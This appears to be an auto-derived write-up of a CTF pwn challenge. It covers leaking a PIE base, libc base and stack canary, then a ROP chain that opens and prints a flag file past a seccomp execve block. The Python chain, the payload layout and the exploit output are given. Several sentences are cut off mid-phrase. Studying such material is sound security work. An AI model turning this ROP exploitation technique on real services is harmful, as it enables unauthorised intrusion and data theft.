# PWN#002 — PIE seal leak, canary leak, close-then-open ROP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE354C6A9FCEEEB0`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWN002.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN002.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

The card reads PWN#002, 150 points, objective "Get a shell on the remote host and read the flag", service at {target_ip} 5001. The artifact is a different vault binary (same file name as #001, different bytes), plus libc.so.6 and ld-linux-x86-64.so.2. Key properties of this solution: The challenge hands you the PIE base. The banner prints Vault seal: %016lx, and that value is base + 0x13a6. Unlike PWN#001, this artifact matches the binary running on the remote — every address taken from the file worked. Still no real shell. The binary installs its own seccomp filter with SECCOMP_RET_KILL for execve (59) and execveat (322), the same filter whose behaviour was confirmed on #001. The flag was read from /flag/flag.txt through ROP.

## Concept

Result: Type: DYN (PIE), GNU_STACK RW (NX on), .got inside GNU_RELRO with FLAGS: NOW PIE (Full RELRO + BIND_NOW), and the binary is stripped. The import list is longer than #001: prctl, open, close, malloc, memset are added. The strings show the same vault family (=== Deep Vault Terminal ===, Enter your name:, Leave a message for the vault keeper:, Message received.) plus two unfamiliar ones: Vault seal: %016lx and /proc/self/status. In main, exactly where the seal is printed: So pie_base = seal - 0x13a6, and the banner value (0000557d493cc3a6) ends in 0x…3a6, matching that offset: the banner is consistent with that artifact offset. Later steps check the addresses used by the chain. The func

## Objective

Reproduce the documented solution for PWN#002 — PIE seal leak, canary leak, close-then-open ROP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Solution
- Result
- Reproduce

## Tools

python, strings, file

## Phases

### analysis: Analysis

Result: Type: DYN (PIE), GNU_STACK RW (NX on), .got inside GNU_RELRO with FLAGS: NOW PIE (Full RELRO + BIND_NOW), and the binary is stripped. The import list is longer than #001: prctl, open, close, malloc, memset are added. The strings show the same vault family (=== Deep Vault Terminal ===, Enter your name:, Leave a message for the vault keeper:, Message received.) plus two unfamiliar ones: Vault seal: %016lx and /proc/self/status. In main, exactly where the seal is printed: So pie_base = seal

```bash
file vault
readelf -hW vault | grep -E 'Type|Entry'
readelf -lW vault | grep -E 'GNU_STACK|GNU_RELRO'
readelf -dW vault | grep -E 'NOW'
```

**Expected:** 0x01468: lea   rax, [rip - 0xda]     ; &main  = base + 0x1395
0x0146f: add   rax, 0x11             ; -> base + 0x13a6
0x01473: mov   rsi, rax
0x01476: lea   rax, [rip + 0xba7]    ; "Vault seal: %016lx\n"
0x01485: call  printf

### exploitation: Solution

Step 1 - PIE base and libc base. Read the banner and compute pie = seal - 0x13a6. Send an 8-byte name with no newline so puts keeps printing the residue at buf+8 (the _IO_2_1_stdout_ pointer left behind by the three setvbuf calls in function 0x1229): (attempts.log). libc base = leaked6 - 0x1e85c0. The libc shipped with #002 has the same sha256 as the one used in #001, and in 001 it was cross-verified several ways (two residue pointers differing by exactly the distance inside the symbol puts; the

```python
g = lambda reg, val: p64(libc + reg) + p64(val)
chain = (g(POP_RDI, 3) + p64(pie + PLT_CLOSE) +            # free slot 3
         g(POP_RDI, pie + PATH_BSS) + p64(pie + PLT_OPEN) +
         g(POP_RDI, 3) + g(POP_RSI, scratch) + g(POP_RDX, 0x100) + p64(pie + PLT_READ) +
         g(POP_RDI, scratch) + p64(pie + PLT_PUTS) +
         p64(pie + LOOP_RET))
payload = b'E' * 72 + canary + p64(saved_rbp) + chain
```

**Expected:** pie 0x562951d55000 libc 0x7fb716bed000 open@plt 0x562951d560c0
canary 007f472d8cded793 L 0x7ffcd6ffd560 verify ret-slot
...
0x01567: lea  rdx, [rip + 0x2af2]     ; base + 0x4060 (encrypted string)
0x01578: xor  eax, 0x5a
0x0157d: lea  rdx, [rip + 0x2aec]     ; base + 0x4070 (plaintext destination)

cipher (15 bytes that main writes at base+0x4060): 75 3c 36 3b 3d 75 3c 36 3b 3d 74 2e 22 2e 5a
plain  (each byte ^ 0x5a):                     '/flag/flag.txt\x00'

### analysis: Result

The flag was printed by the service (exploit-output.txt). The card says "get a shell", but the seccomp filter in the binary blocks execve/execveat, so the flag was read straight from /flag/flag.txt.

```bash
python getflag2.py
```

**Expected:** pie base : 0x557844828000
libc base: 0x7fe985fa5000
canary   : 007e6d2e12a7780e
payload  : 224 bytes
FLAG     : <REDACTED_FLAG>
...
<REDACTED_FLAG>

### analysis: Reproduce

Requires: the service at {target_ip}:5001 still running, Python 3 (the script only uses socket + struct), and the libc.so.6 shipped with PWN#001 for offset comparison. The script: reads the banner to get the PIE base → leaks libc from the residue at buf+8 → leaks the canary with 73 bytes → sends the 224-byte chain close(3) → open(base+0x4070) → read(3, scratch, 0x100) → puts(scratch). The remote service is no longer available, so the exploit cannot be rerun. The recorded leak sizes and chain

```bash
cd pwn002
python getflag2.py
```

### analysis: Reproduce (command 2)

Requires: the service at {target_ip}:5001 still running, Python 3 (the script only uses socket + struct), and the libc.so.6 shipped with PWN#001 for offset comparison. The script: reads the banner to get the PIE base → leaks libc from the residue at buf+8 → leaks the canary with 73 bytes → sends the 224-byte chain close(3) → open(base+0x4070) → read(3, scratch, 0x100) → puts(scratch). The remote service is no longer available, so the exploit cannot be rerun. The recorded leak sizes and chain

```bash
python -c "d=open('libc.so.6','rb').read();print(hex(d.find(b'\x5f\xc3',0x28400)))"
grep -A3 'seccomp installer' vault2_disasm.txt
```

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWN002.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN002.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
